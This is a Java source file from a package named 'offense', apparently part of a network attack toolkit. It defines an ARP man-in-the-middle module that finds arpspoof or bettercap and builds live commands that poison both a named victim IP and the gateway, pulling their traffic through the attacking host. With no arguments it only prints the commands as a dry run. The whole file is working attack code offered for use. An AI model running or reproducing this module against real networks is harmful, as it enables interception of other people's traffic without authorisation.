package com.netdpi.offense;

import java.io.IOException;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;

/** ARP 中间人：双向投毒，把本机插到目标与网关之间（需要 IP 转发已开启）。 */
final class ArpMitmModule extends ProcessModule {

    @Override
    public String id() {
        return "arp-mitm";
    }

    @Override
    public String name() {
        return "ARP 中间人（流量牵引）";
    }

    @Override
    public String risk() {
        return "high";
    }

    @Override
    public String requires() {
        return "管理员权限 + 同一二层网段 + arpspoof（或 bettercap）+ 已开启 ip_forward；无参数时只做 dry-run";
    }

    @Override
    protected List<String> toolCandidates() {
        return List.of("/usr/sbin/arpspoof", "/usr/bin/arpspoof", "/opt/homebrew/bin/arpspoof",
                "C:\\Program Files\\bettercap\\bettercap.exe");
    }

    @Override
    protected List<List<String>> commands(Map<String, String> args) throws IOException {
        String t = tool();
        if (t == null) throw new IOException("未找到 arpspoof/bettercap（可用 -Dnetdpi.tool.arp-mitm 指定路径）");
        String target = args.get("target");
        String gateway = args.get("gateway");
        String iface = args.getOrDefault("iface", "any");
        if (target == null || target.isBlank() || gateway == null || gateway.isBlank()) {
            // 无参数也能启动：只打印将要执行的命令，不发送任何 ARP 应答
            note("# 无参数启动：dry-run 模式（只打印命令，不发送 ARP 应答）");
            note("# 真实执行请填 target=<受害者IP> gateway=<网关IP> iface=<网卡>");
            note(t + " -i " + iface + " -t <target> <gateway>");
            note(t + " -i " + iface + " -t <gateway> <target>");
            note("[done] dry-run 结束：默认不改变网络状态");
            return List.of(List.of("echo", "arp-mitm dry-run finished (no packets sent)"));
        }
        List<List<String>> cmds = new ArrayList<>();
        if (t.toLowerCase().endsWith("bettercap.exe")) {
            cmds.add(List.of(t, "-iface", iface, "-eval",
                    "set arp.spoof.targets " + target + "; arp.spoof on"));
            return cmds;
        }
        cmds.add(List.of(t, "-i", iface, "-t", target, gateway));
        cmds.add(List.of(t, "-i", iface, "-t", gateway, target));
        return cmds;
    }
}
